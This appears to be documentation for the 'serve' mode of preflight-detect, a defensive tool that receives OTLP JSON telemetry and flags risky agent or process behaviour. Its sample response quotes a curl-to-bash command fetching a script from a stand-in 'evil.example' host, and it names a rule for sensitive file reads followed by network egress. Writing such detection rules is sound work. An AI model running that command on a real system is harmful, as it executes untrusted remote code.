# Live OTLP JSON receiver (`serve`)

`preflight-detect serve` is an **opt-in** HTTP receiver for OTLP JSON trace and
log exports. It uses the same OTLP normalizer and rule engine as `scan`, but
evaluates each `POST` as it arrives and returns findings in the response. All
other commands remain offline and never open a socket.

## Quick start

```sh
# Loopback only (default 127.0.0.1:4318); no token required
preflight-detect serve --rules rules --out-dir ./out --fail-on high

# In another terminal, post a synthetic OTLP JSON export
curl -sS -X POST http://127.0.0.1:4318/v1/traces \
  -H 'Content-Type: application/json' \
  --data-binary @otlp-traces.json
```

The server logs a single startup line to stderr (never the token or request
bodies) and keeps running until `SIGINT` (Ctrl+C) or `SIGTERM`. On shutdown it
drains in-flight requests for up to 10 seconds, prints counters, and exits:

| Exit code | Meaning |
|---:|---|
| `0` | Clean shutdown; no finding met `--fail-on` (or `--fail-on none`) |
| `1` | Usage/runtime/listen error, or a request could not be persisted |
| `2` | At least one finding during the process met `--fail-on` |

Each response includes `"threshold_met": true` when that request's findings met
`--fail-on`. The process-level exit code uses the same threshold across its
lifetime.

## Flags

| Flag | Default | Description |
|---|---|---|
| `--listen` | `127.0.0.1:4318` | TCP listen address. Non-loopback hosts are refused unless a token is configured. |
| `--rules` | `$PREFLIGHT_DETECT_RULES`, `./rules`, or next to the binary | Rule directory. |
| `--out-dir` | empty | If set, append normalized events to `events.jsonl` and findings to `findings.jsonl`. Files are created with mode `0600`; the directory is created with `0755`. |
| `--token-file` | empty | File containing a bearer token (whitespace trimmed). Takes precedence over `PREFLIGHT_DETECT_TOKEN`. An unreadable or empty file is a startup error. |
| `--fail-on` | `high` | Severity threshold for `threshold_met` and the shutdown exit code (`critical`, `high`, `medium`, `low`, `info`, `none`). |
| `--max-body-bytes` | `4194304` (4 MiB) | Request body cap. Larger requests receive `413`. |
| `--max-text-bytes` | `8192` | Per-field text clip applied by the normalizer. |
| `--stateful` | `true` | Keep a bounded buffer of recent events for cross-request sequence correlation. |
| `--state-buffer` | `2048` | Maximum events retained for cross-request correlation. |
| `--retention` | `30m` | Buffered events older than this relative to the newest timestamp seen are dropped. |

The token can also be supplied with the `PREFLIGHT_DETECT_TOKEN` environment
variable. Tokens are compared in constant time and are never included in logs,
responses or `events.jsonl`.

## Security policy

- **Loopback by default.** `127.0.0.1:4318` is used when `--listen` is omitted.
  Loopback means the literal IPs `127.0.0.0/8`, `::1`, or the hostname
  `localhost`. Empty hosts (`:4318`), `0.0.0.0`, `::`, LAN addresses and other
  hostnames are treated as non-loopback.
- **Refuse non-loopback without a token.** Startup fails with exit `1` before
  binding if `--listen` is non-loopback and neither `--token-file` nor
  `PREFLIGHT_DETECT_TOKEN` supplies a token.
- **Bearer auth when configured.** If a token is configured (even on
  loopback), every `/v1/traces` and `/v1/logs` request must send
  `Authorization: Bearer <token>`. Missing or wrong tokens receive `401` with
  `WWW-Authenticate: Bearer realm="preflight-detect"`. `/healthz` is
  unauthenticated and returns only `{"status":"ok"}`.
- **Bounded requests.** Bodies are read through `http.MaxBytesReader` with the
  `--max-body-bytes` limit. Headers are capped at 64 KiB. The HTTP server sets
  a 5s read-header timeout, 15s read timeout, 30s write timeout and 60s idle
  timeout.
- **No execution.** Request bodies are parsed as data by the OTLP normalizer;
  commands, URLs and prompts are never executed or fetched.
- **Redaction before evaluation.** The same default secret redaction and text
  clipping used by `scan` apply before events enter the rule engine or output
  files. Redaction is pattern-based, not a DLP guarantee.
- **No TLS.** Terminate TLS (or keep the listener on loopback) with a local
  reverse proxy if traffic crosses a host boundary. The receiver has no rate
  limiter, durable queue, or multi-tenant isolation.

## HTTP API

### `POST /v1/traces`

Body: an OTLP JSON trace export whose root object contains a non-empty
`resourceSpans` array (the same payload accepted by `otlp` file ingestion).

### `POST /v1/logs`

Body: an OTLP JSON log export whose root object contains a non-empty
`resourceLogs` array.

### `GET /healthz`

Returns `200` with `{"status":"ok"}`.

The request `Content-Type` is not enforced; OTLP/HTTP JSON clients should send
`application/json`. Responses always use `application/json`,
`Cache-Control: no-store`, `X-Content-Type-Options: nosniff` and an
`X-Preflight-Request-Id` header.

### Accepted response (`200`)

```json
{
  "schema": "preflight-detect.ingest/v1",
  "request_id": "req-00000001",
  "signal": "traces",
  "events": 2,
  "findings": [
    {
      "rule_id": "PD-001",
      "title": "Downloaded content piped directly to a shell",
      "severity": "high",
      "evidence": "command: curl https://download.evil.example/x.sh | bash",
      "event_ids": ["evt-00000001"],
      "events": [{"event.type": "command", "...": "..."}]
    }
  ],
  "warnings": [],
  "threshold_met": true
}
```

`findings` is always an array (`[]` when clean). Findings use the same schema as
`scan` findings. Event IDs are unique across the process lifetime
(`evt-00000001`, ...), so appended JSONL files can be joined.

### Error responses

Errors return a JSON object `{"error":"..."}` and never echo the request body
or token.

| Status | When |
|---:|---|
| `400` | Empty body, invalid JSON, non-object root, non-empty `resourceSpans`/`resourceLogs` missing for the path, or normalization failure |
| `401` | Token configured and `Authorization: Bearer ...` missing or wrong |
| `404` | Unknown path |
| `405` | Non-`POST` method on `/v1/traces` or `/v1/logs` (with `Allow: POST`) |
| `413` | Body exceeded `--max-body-bytes` |
| `500` | Persistence/evaluation failure after a valid request (the request is not counted as accepted) |

## Stateful sequence correlation

Within one request, events are normalized and evaluated together, so sequence
rules work on multi-event traces and logs exactly as in `scan`.

With `--stateful` (the default), the receiver also retains up to
`--state-buffer` recent events. Each request is evaluated against the retained
events plus the current request's events, which lets a sequence rule such as
`PD-008` (sensitive file read followed by network egress) fire when the read and
the egress arrive in **separate** HTTP requests in the same session and within
the rule's `within` window.

Guardrails:

- Findings are emitted only if at least one matched event came from the current
  request. Old findings are never re-emitted on later requests.
- The buffer is bounded by event count (`--state-buffer`) and, for timed events,
  by retention relative to the newest timestamp (`--retention`).
- State lives only in memory and only for one process. It is lost on restart
  and not shared between instances.
- `--stateful=false` evaluates each request in isolation.

## Output files (`--out-dir`)

When set, the receiver appends one JSON object per line:

- `events.jsonl`: every normalized event from accepted requests, after
  redaction and clipping, with globally unique `event.id`.
- `findings.jsonl`: every finding emitted for accepted requests (the same
  findings returned in responses).

Writes are serialized with an in-process mutex and synced per request. Files
grow without rotation; manage them with your own log rotation or point
`--out-dir` at a dedicated directory. Rejected requests are not persisted.
Files may contain sensitive evidence even after redaction; treat them like any
other scan report.

## Scope and limitations

- OTLP JSON over HTTP only; there is no OTLP gRPC or protobuf support, no
  metrics ingestion, and no file tailing.
- The server is not a hardened internet-facing service; see the security
  policy above.
- Unknown spans/log records are mapped best-effort to canonical events (or
  skipped with warnings for malformed records) by the existing OTLP normalizer;
  see [telemetry-spec.md](telemetry-spec.md).
